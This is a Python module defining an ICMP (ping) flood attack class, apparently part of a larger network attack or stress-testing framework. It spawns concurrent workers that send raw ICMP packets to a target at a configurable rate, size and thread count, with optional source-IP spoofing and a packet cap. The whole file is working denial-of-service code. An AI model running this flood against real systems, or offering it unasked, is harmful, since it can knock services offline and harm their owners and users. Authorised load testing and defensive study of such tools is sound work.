import asyncio
from typing import Any

import structlog

from attack.base import BaseAttacker
from core.rate_controller import GlobalRateController
from utils.packet import PacketCrafter

logger = structlog.get_logger(__name__)


class ICMPFloodAttack(BaseAttacker):
    name = "icmp_flood"
    description = "ICMP (ping) flood attack"

    async def run(
        self,
        target: str = "",
        rate: int = 1000,
        packet_size: int = 64,
        threads: int = 10,
        spoof: bool = False,
        source_ip: str = "",
        max_packets: int = 0,
        **kwargs: Any,
    ) -> None:
        if not PacketCrafter.PACKET_AVAILABLE:
            logger.error("scapy_required", message="ICMP flood requires scapy. Install with: pip install scapy")
            self.session.fail("scapy not available")
            return

        if spoof and not source_ip:
            self.session.fail("ICMP spoofing requires an explicit owned source_ip")
            return
        controller = GlobalRateController(rate)

        async def worker() -> None:
            while not self.session.is_stopped:
                await self.session._pause_event.wait()
                await controller.acquire()
                if max_packets and self.session.stats.requests_attempted >= max_packets:
                    self.session.stop()
                    return
                self.session.stats.requests_attempted += 1
                pkt = PacketCrafter.craft_icmp(source_ip or None, target, payload_size=packet_size)
                if pkt and PacketCrafter.send_raw(pkt):
                    self.session.stats.packets_sent += 1
                    self.session.stats.packets_local_sent += 1
                    self.session.stats.bytes_sent += packet_size + 28
                else:
                    self.session.stats.errors += 1
                if max_packets and self.session.stats.requests_attempted >= max_packets:
                    self.session.stop()

        tasks = [asyncio.create_task(worker()) for _ in range(threads)]
        self.session._rate_samples = controller.samples

        try:
            await self.session.wait_for_stop()
        finally:
            for task in tasks:
                task.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)
